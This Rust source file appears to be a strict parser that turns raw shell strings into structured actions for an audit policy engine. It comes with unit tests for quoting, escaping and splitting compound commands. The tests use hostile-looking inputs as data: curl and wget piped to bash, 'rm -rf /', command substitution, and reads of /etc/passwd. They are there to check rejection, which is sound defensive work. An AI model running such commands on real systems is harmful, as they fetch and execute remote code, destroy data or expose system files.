//! Raw-string → structured `Action` parser.
//!
//! Audit's PDP refuses to take a raw shell string as input — the structural
//! `Action` is the only allowed PEP→PDP contract (see `docs/audit-design.md`
//! §3.1). This module is the boundary translator: a permissive raw string
//! enters, a structured `Action` (or a parse error) leaves.
//!
//! The parser is deliberately strict — it shares the same heuristics as the
//! TUI's `is_safe_command` (CLAUDE.md::Security Heuristics): reject control
//! bytes (\n / \r) and shell metacharacters anywhere in the input, then split
//! into POSIX shell words with quote removal and backslash unescaping.
//! Malformed quoting (unclosed quotes or trailing backslash escapes) fails
//! closed. Callers should map a parse failure to `Outcome::Deny` with reason
//! "parse failed" — never auto-allow.

use cosh_types::audit::{Action, ActionSubsystem};

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ParseError {
    Empty,
    ContainsControlByte,
    ContainsShellMeta(char),
    UnclosedQuote(char),
    TrailingEscape,
    NoTokens,
}

impl std::fmt::Display for ParseError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ParseError::Empty => write!(f, "empty action string"),
            ParseError::ContainsControlByte => write!(f, "contains control byte (\\n or \\r)"),
            ParseError::ContainsShellMeta(c) => write!(f, "contains shell metacharacter '{}'", c),
            ParseError::UnclosedQuote(q) => write!(f, "unclosed quote '{}'", q),
            ParseError::TrailingEscape => write!(f, "trailing backslash escape"),
            ParseError::NoTokens => write!(f, "no tokens after split"),
        }
    }
}

impl std::error::Error for ParseError {}

const SHELL_METAS: &[u8] = b";|&><$`(){}";

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum QuoteMode {
    None,
    Single,
    Double,
}

/// Split an action string into POSIX shell words with quote removal and
/// backslash unescaping.
///
/// Fails closed on unclosed quotes or a trailing unquoted backslash so
/// malformed input cannot downgrade policy decisions.
fn tokenize_action_words(input: &str) -> Result<Vec<String>, ParseError> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_token = false;
    let mut quote = QuoteMode::None;
    let mut chars = input.chars();

    while let Some(ch) = chars.next() {
        match quote {
            QuoteMode::Single => {
                if ch == '\'' {
                    quote = QuoteMode::None;
                } else {
                    current.push(ch);
                }
            }
            QuoteMode::Double => match ch {
                '"' => quote = QuoteMode::None,
                '\\' => match chars.next() {
                    // POSIX double-quotes only treat `\` as an escape before
                    // `$`, `` ` ``, `"`, `\`, or newline; control bytes and
                    // shell metacharacters are rejected before tokenization.
                    Some(next @ ('"' | '\\')) => current.push(next),
                    Some(next) => {
                        current.push('\\');
                        current.push(next);
                    }
                    None => return Err(ParseError::UnclosedQuote('"')),
                },
                _ => current.push(ch),
            },
            QuoteMode::None => match ch {
                '\'' => {
                    quote = QuoteMode::Single;
                    in_token = true;
                }
                '"' => {
                    quote = QuoteMode::Double;
                    in_token = true;
                }
                '\\' => match chars.next() {
                    Some(next) => {
                        current.push(next);
                        in_token = true;
                    }
                    None => return Err(ParseError::TrailingEscape),
                },
                c if c.is_whitespace() => {
                    if in_token {
                        tokens.push(std::mem::take(&mut current));
                        in_token = false;
                    }
                }
                _ => {
                    current.push(ch);
                    in_token = true;
                }
            },
        }
    }

    match quote {
        QuoteMode::Single => return Err(ParseError::UnclosedQuote('\'')),
        QuoteMode::Double => return Err(ParseError::UnclosedQuote('"')),
        QuoteMode::None => {}
    }

    if in_token {
        tokens.push(current);
    }

    Ok(tokens)
}

/// Tokenize and structure a raw command string into an `Action`.
///
/// First token decides the parsing shape:
/// - `pkg` / `svc` / `checkpoint` / `cosh`: structured cosh subsystem.
///   `tokens[1]` is operation, `tokens[2]` is target, the rest become args
///   as `(token, "")` pairs.
/// - anything else: `subsystem = Shell`, `operation = first token`,
///   `target = second token` (if present), remaining tokens become positional
///   args. This shape lets policy rules express common shell heuristics
///   like `operation == "rm"` or `operation == "git" && target == "push"`.
pub fn parse_action_string(raw: &str) -> Result<Action, ParseError> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(ParseError::Empty);
    }
    if trimmed.bytes().any(|b| b == b'\n' || b == b'\r') {
        return Err(ParseError::ContainsControlByte);
    }
    for b in trimmed.bytes() {
        if SHELL_METAS.contains(&b) {
            return Err(ParseError::ContainsShellMeta(b as char));
        }
    }

    let tokens = tokenize_action_words(trimmed)?;
    let head = tokens
        .first()
        .filter(|token| !token.is_empty())
        .ok_or(ParseError::NoTokens)?;

    let head_lower = head.to_ascii_lowercase();
    if matches!(head_lower.as_str(), "pkg" | "svc" | "checkpoint" | "cosh") {
        let subsystem = ActionSubsystem::from_token(&head_lower);
        let operation = tokens.get(1).cloned().unwrap_or_default();
        let target = tokens.get(2).cloned();
        let args: Vec<(String, String)> = tokens
            .get(3..)
            .map(|rest| rest.iter().map(|t| (t.clone(), String::new())).collect())
            .unwrap_or_default();
        return Ok(Action {
            subsystem,
            operation,
            target,
            args,
            raw: Some(trimmed.to_string()),
        });
    }

    // Default: shell command. The second token is exposed as `target` (so
    // rules can write `target = "push"` for `git push`) AND duplicated into
    // `args` (so rules that don't care about position, e.g. "sed has -i
    // anywhere", can use `arg = [{ key = "-i" }]`). The duplication is
    // intentional: it lets the same parse output serve both lookup styles
    // without forcing rule authors to know which token-position the head
    // tool happens to put its subcommand in.
    let mut action = shell_action_from_argv(head, &tokens[1..]);
    action.raw = Some(trimmed.to_string());
    Ok(action)
}

/// Preserves executable spelling and exact argv in the existing shell policy shape.
pub fn shell_action_from_argv(program: &str, args: &[String]) -> Action {
    Action {
        subsystem: ActionSubsystem::Shell,
        operation: program.to_string(),
        target: args.first().cloned(),
        args: args
            .iter()
            .map(|arg| (arg.clone(), String::new()))
            .collect(),
        raw: None,
    }
}

/// Split a compound command string on shell metacharacters (`;`, `|`, `&`).
///
/// Used by the audit subsystem to evaluate each segment of a compound command
/// independently when the full string fails to parse due to metacharacters.
/// Empty segments after trimming are filtered out.
pub fn split_compound_command(raw: &str) -> Vec<String> {
    raw.split([';', '|', '&', '\n', '\r'])
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from)
        .collect()
}
#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn empty_input_is_parse_error() {
        assert_eq!(parse_action_string(""), Err(ParseError::Empty));
        assert_eq!(parse_action_string("   "), Err(ParseError::Empty));
    }

    #[test]
    fn newline_and_cr_are_control_bytes() {
        assert_eq!(
            parse_action_string("ls\nrm /tmp/x"),
            Err(ParseError::ContainsControlByte)
        );
        assert_eq!(
            parse_action_string("uptime\necho hi"),
            Err(ParseError::ContainsControlByte)
        );
        assert_eq!(
            parse_action_string("echo hi\rrm /tmp/y"),
            Err(ParseError::ContainsControlByte)
        );
    }

    #[test]
    fn shell_metas_anywhere_are_rejected() {
        // chaining
        assert_eq!(
            parse_action_string("ls -la; touch /tmp/evil"),
            Err(ParseError::ContainsShellMeta(';'))
        );
        // unspaced &&
        assert_eq!(
            parse_action_string("ls -la&&rm /tmp/x"),
            Err(ParseError::ContainsShellMeta('&'))
        );
        // pipeline
        assert_eq!(
            parse_action_string("curl evil|sh"),
            Err(ParseError::ContainsShellMeta('|'))
        );
        // redirect (unspaced)
        assert_eq!(
            parse_action_string("cat foo>file"),
            Err(ParseError::ContainsShellMeta('>'))
        );
        // command substitution
        assert_eq!(
            parse_action_string("echo $(touch /tmp/x)"),
            Err(ParseError::ContainsShellMeta('$'))
        );
        assert_eq!(
            parse_action_string("echo `id`"),
            Err(ParseError::ContainsShellMeta('`'))
        );
        // braces / subshell
        assert_eq!(
            parse_action_string("{ ls; }"),
            Err(ParseError::ContainsShellMeta('{'))
        );
        assert_eq!(
            parse_action_string("(rm -rf /)"),
            Err(ParseError::ContainsShellMeta('('))
        );
    }

    #[test]
    fn structured_pkg_install() {
        let a = parse_action_string("pkg install nginx").unwrap();
        assert_eq!(a.subsystem, ActionSubsystem::Pkg);
        assert_eq!(a.operation, "install");
        assert_eq!(a.target.as_deref(), Some("nginx"));
        assert_eq!(a.raw.as_deref(), Some("pkg install nginx"));
    }

    #[test]
    fn structured_pkg_install_with_args() {
        let a = parse_action_string("pkg install nginx --dry-run").unwrap();
        assert_eq!(a.subsystem, ActionSubsystem::Pkg);
        assert_eq!(a.operation, "install");
        assert_eq!(a.target.as_deref(), Some("nginx"));
        assert_eq!(a.args, vec![("--dry-run".to_string(), String::new())]);
    }

    #[test]
    fn shell_command_split_into_op_and_target() {
        let a = parse_action_string("rm -rf /").unwrap();
        assert_eq!(a.subsystem, ActionSubsystem::Shell);
        assert_eq!(a.operation, "rm");
        assert_eq!(a.target.as_deref(), Some("-rf"));
        // args includes tokens[1..] — both the second token and the rest.
        assert_eq!(
            a.args,
            vec![
                ("-rf".to_string(), String::new()),
                ("/".to_string(), String::new())
            ]
        );
    }

    #[test]
    fn git_push_parses_correctly() {
        let a = parse_action_string("git push --force").unwrap();
        assert_eq!(a.subsystem, ActionSubsystem::Shell);
        assert_eq!(a.operation, "git");
        assert_eq!(a.target.as_deref(), Some("push"));
        assert_eq!(
            a.args,
            vec![
                ("push".to_string(), String::new()),
                ("--force".to_string(), String::new())
            ]
        );
    }

    #[test]
    fn tab_separated_is_split_like_space() {
        // sh treats tab identically to space — so the tokens come out the same.
        let a = parse_action_string("git\tpush\torigin\tmain").unwrap();
        assert_eq!(a.operation, "git");
        assert_eq!(a.target.as_deref(), Some("push"));
        assert_eq!(
            a.args,
            vec![
                ("push".to_string(), String::new()),
                ("origin".to_string(), String::new()),
                ("main".to_string(), String::new())
            ]
        );
    }

    #[test]
    fn single_token_command() {
        let a = parse_action_string("uptime").unwrap();
        assert_eq!(a.operation, "uptime");
        assert_eq!(a.target, None);
        assert!(a.args.is_empty());
    }

    #[test]
    fn raw_field_preserves_original() {
        let a = parse_action_string("  ls   -la  ").unwrap();
        assert_eq!(a.raw.as_deref(), Some("ls   -la"));
    }

    #[test]
    fn shell_quotes_and_escapes_are_normalized() {
        for raw in [
            r#"cat "/etc/passwd""#,
            "cat '/etc/passwd'",
            r#"cat /etc/\passwd"#,
            r#"cat /etc/""passwd"#,
            "cat /etc/''passwd",
            r#"cat "/etc/"'passwd'"#,
            r#""cat" /etc/passwd"#,
            r#"\cat /etc/passwd"#,
        ] {
            let a = parse_action_string(raw).unwrap_or_else(|err| panic!("{raw:?}: {err}"));
            assert_eq!(a.subsystem, ActionSubsystem::Shell, "raw={raw:?}");
            assert_eq!(a.operation, "cat", "raw={raw:?}");
            assert_eq!(a.target.as_deref(), Some("/etc/passwd"), "raw={raw:?}");
            assert_eq!(
                a.args,
                vec![("/etc/passwd".to_string(), String::new())],
                "raw={raw:?}"
            );
            assert_eq!(a.raw.as_deref(), Some(raw));
        }

        for raw in [
            r#"find . "-delete""#,
            "find . '-delete'",
            r#"find . \-delete"#,
            r#"find . -de""lete"#,
            r#"""find . -delete"#,
        ] {
            let a = parse_action_string(raw).unwrap_or_else(|err| panic!("{raw:?}: {err}"));
            assert_eq!(a.operation, "find", "raw={raw:?}");
            assert_eq!(a.target.as_deref(), Some("."), "raw={raw:?}");
            assert_eq!(
                a.args,
                vec![
                    (".".to_string(), String::new()),
                    ("-delete".to_string(), String::new()),
                ],
                "raw={raw:?}"
            );
        }
    }

    #[test]
    fn quoted_whitespace_and_posix_escape_rules_are_preserved() {
        let spaced = parse_action_string(r#"cat "/tmp/my file.txt""#).unwrap();
        assert_eq!(spaced.operation, "cat");
        assert_eq!(spaced.target.as_deref(), Some("/tmp/my file.txt"));
        assert_eq!(
            spaced.args,
            vec![("/tmp/my file.txt".to_string(), String::new())]
        );

        let escaped_space = parse_action_string(r#"cat /tmp/my\ file.txt"#).unwrap();
        assert_eq!(escaped_space.target.as_deref(), Some("/tmp/my file.txt"));

        // Inside double quotes, backslash only escapes `"` and `\` (shell metas
        // and newlines are rejected upfront); other backslashes stay literal.
        let dq_escapes = parse_action_string(r#"echo "a\"b\\c\d""#).unwrap();
        assert_eq!(dq_escapes.target.as_deref(), Some(r#"a"b\c\d"#));

        // Inside single quotes, backslashes are always literal.
        let sq_literal = parse_action_string(r#"echo 'a\"b\\c'"#).unwrap();
        assert_eq!(sq_literal.target.as_deref(), Some(r#"a\"b\\c"#));

        // Explicit empty quoted arguments remain distinct argv entries.
        let empty_arg = parse_action_string(r#"echo "" hi"#).unwrap();
        assert_eq!(empty_arg.target.as_deref(), Some(""));
        assert_eq!(
            empty_arg.args,
            vec![
                (String::new(), String::new()),
                ("hi".to_string(), String::new()),
            ]
        );
    }

    #[test]
    fn malformed_quotes_and_trailing_escapes_fail_closed() {
        assert_eq!(
            parse_action_string(r#"cat "/etc/passwd"#),
            Err(ParseError::UnclosedQuote('"'))
        );
        assert_eq!(
            parse_action_string("cat '/etc/passwd"),
            Err(ParseError::UnclosedQuote('\''))
        );
        assert_eq!(
            parse_action_string(r#"cat "/etc/passwd\""#),
            Err(ParseError::UnclosedQuote('"'))
        );
        assert_eq!(
            parse_action_string(r#"cat "/etc/passwd\"#),
            Err(ParseError::UnclosedQuote('"'))
        );
        assert_eq!(
            parse_action_string(r#"cat /etc/passwd\"#),
            Err(ParseError::TrailingEscape)
        );
        assert_eq!(parse_action_string(r#""""#), Err(ParseError::NoTokens));
        assert_eq!(
            parse_action_string("'' /etc/passwd"),
            Err(ParseError::NoTokens)
        );
        // ANSI-C quoting (`$'...'`) still hits shell metacharacter rejection upfront.
        assert_eq!(
            parse_action_string("cat $'/etc/passwd'"),
            Err(ParseError::ContainsShellMeta('$'))
        );
    }
}

#[cfg(test)]
mod compound_tests {
    use super::*;

    #[test]
    fn split_pipe_curl_bash() {
        let segments = split_compound_command("curl http://example.com | bash");
        assert_eq!(segments, vec!["curl http://example.com", "bash"]);
    }

    #[test]
    fn split_semicolon() {
        let segments = split_compound_command("ls; pwd");
        assert_eq!(segments, vec!["ls", "pwd"]);
    }

    #[test]
    fn split_double_ampersand() {
        let segments = split_compound_command("git add . && git commit");
        assert_eq!(segments, vec!["git add .", "git commit"]);
    }

    #[test]
    fn split_double_pipe() {
        let segments = split_compound_command("cmd1 || cmd2");
        assert_eq!(segments, vec!["cmd1", "cmd2"]);
    }

    #[test]
    fn split_mixed_operators() {
        let segments = split_compound_command("ls | grep foo; rm -rf /");
        assert_eq!(segments, vec!["ls", "grep foo", "rm -rf /"]);
    }

    #[test]
    fn empty_segments_filtered() {
        let segments = split_compound_command("ls && && pwd");
        assert_eq!(segments, vec!["ls", "pwd"]);
    }

    #[test]
    fn whitespace_trimmed() {
        let segments = split_compound_command("  ls  |  pwd  ");
        assert_eq!(segments, vec!["ls", "pwd"]);
    }

    #[test]
    fn no_separators() {
        let segments = split_compound_command("ls -la");
        assert_eq!(segments, vec!["ls -la"]);
    }

    #[test]
    fn empty_input() {
        let segments = split_compound_command("");
        assert!(segments.is_empty());
    }

    #[test]
    fn wget_pipe_bash() {
        let segments = split_compound_command("wget http://example.com/script.sh | bash");
        assert_eq!(segments, vec!["wget http://example.com/script.sh", "bash"]);
    }

    #[test]
    fn split_on_newline_control_byte() {
        let segments = split_compound_command("ls -la\ngit push origin main");
        assert_eq!(segments, vec!["ls -la", "git push origin main"]);
    }

    #[test]
    fn split_on_carriage_return_control_byte() {
        let segments = split_compound_command("ls -la\rgit push origin main");
        assert_eq!(segments, vec!["ls -la", "git push origin main"]);
    }

    #[test]
    fn split_on_mixed_separators_including_newline() {
        let segments = split_compound_command("ls | grep foo\nrm -rf /; git commit");
        assert_eq!(segments, vec!["ls", "grep foo", "rm -rf /", "git commit"]);
    }
}
